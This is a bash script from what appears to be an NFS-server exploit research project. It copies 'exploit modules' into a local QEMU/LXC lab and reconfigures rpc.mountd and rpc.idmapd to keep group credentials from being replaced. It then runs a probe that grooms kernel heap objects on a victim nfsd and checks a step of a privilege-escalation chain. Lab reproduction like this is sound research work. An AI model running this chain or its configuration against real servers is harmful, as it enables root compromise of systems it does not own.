#!/usr/bin/env bash
# lab_gid_repro.sh -- reproduce the auth.unix.gid credential-replacement
# problem (and the working configuration) on the local QEMU/LXC lab.
#
#   ./experiments/lab_gid_repro.sh blocked     # rpc.mountd/rpc.idmapd up
#   ./experiments/lab_gid_repro.sh preserved   # listeners killed, cache flush
#
# It ssh's into lab/vm (port 2222), copies the current exploit modules, and
# runs probe_gid_preservation.py against the nfsd container (10.0.3.50:2049).
# The probe builds one real victim (fill96 + 42-slot session + 14-gid primes)
# and reports whether the stored cr_group_info pointers are 64-byte objects
# (preserved) or the server's kmalloc-8 groups_alloc(0) (replaced).
#
# "preserved" is the full-chain configuration: rpc.idmapd is gone and
# rpc.mountd is started WITHOUT --manage-gids.  mountd is still needed to
# serve the nfsd.export/nfsd.fh upcalls (without it p0 cannot resolve the
# export), but it must NOT open auth.unix.gid -- then cache_check() returns
# -ENOENT and svcauth_unix_set_client() keeps the wire group_info.  Never
# systemctl stop nfs-mountd: that also stops nfs-server and has wedged the
# lab.  "blocked" runs mountd WITH --manage-gids (the Debian default).
set -uo pipefail
cd "$(dirname "$0")/.."

MODE=${1:-blocked}
SPORT=${LAB_SSH_PORT:-2222}
KEY=lab/vm/id_lab
HOST=10.0.3.50
PORT=2049
FILL=${FILL:-512}
SSH=(ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
     -o LogLevel=ERROR -o ConnectTimeout=5 -i "$KEY" -p "$SPORT"
     lab@127.0.0.1)
SCP=(scp -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
     -i "$KEY" -P "$SPORT")

log() { printf '[gid-repro] %s\n' "$*"; }

ct() { "${SSH[@]}" "sudo -n lxc-attach -n nfsd -- sh -c '$*'"; }

log "copying exploit modules into the lab VM"
"${SCP[@]}" nfs2root.py experiments/*.py lab@127.0.0.1:/home/lab/nfs2root/experiments/ || {
    log "scp failed (is the lab up? ./lab/lab.sh up)"; exit 2; }

case "$MODE" in
  blocked)
    log "ensuring rpc.mountd and rpc.idmapd listeners exist"
    ct 'pgrep -x rpc.mountd >/dev/null || /usr/sbin/rpc.mountd --manage-gids >/dev/null 2>&1 &'
    ct 'pgrep -x rpc.idmapd >/dev/null || /usr/sbin/rpc.idmapd >/dev/null 2>&1 &'
    sleep 2
    ct 'echo 1 > /proc/net/rpc/auth.unix.gid/flush 2>/dev/null || true'
    ;;
  preserved)
    log "idmapd off; mountd WITHOUT --manage-gids (export caches still served)"
    ct 'pkill -9 -x rpc.mountd 2>/dev/null; pkill -9 -x rpc.idmapd 2>/dev/null; sleep 1;
        setsid /usr/sbin/rpc.mountd >/var/log/mountd-nogids.log 2>&1 </dev/null &
        sleep 2; echo 1 > /proc/net/rpc/auth.unix.gid/flush 2>/dev/null || true'
    log "waiting 35 s for cache_listeners_exist() to go false"
    sleep 35
    log "listeners: auth.unix.gid must be empty; nfsd.export/nfsd.fh must show mountd"
    ct 'for c in auth.unix.gid nfsd.export nfsd.fh; do echo -n "$c: "; fuser /proc/net/rpc/$c/channel 2>&1 | sed "s/^ *//"; done'
    ;;
  *)
    log "usage: $0 [blocked|preserved]"; exit 2 ;;
esac

log "running the one-victim gid-preservation probe ($MODE)"
"${SSH[@]}" "cd /home/lab/nfs2root/experiments && sudo -n env FILL=$FILL \
    BOOT_ID=gid_$MODE TF_LIVE_JSONL=/tmp/tf2_gid_$MODE.jsonl \
    python3 probe_gid_preservation.py $HOST $PORT --kc" 2>&1 | tail -25
rc=${PIPESTATUS[0]}
log "probe exit=$rc (0 preserved/inconclusive, 2 replaced, 3 error)"
exit "$rc"
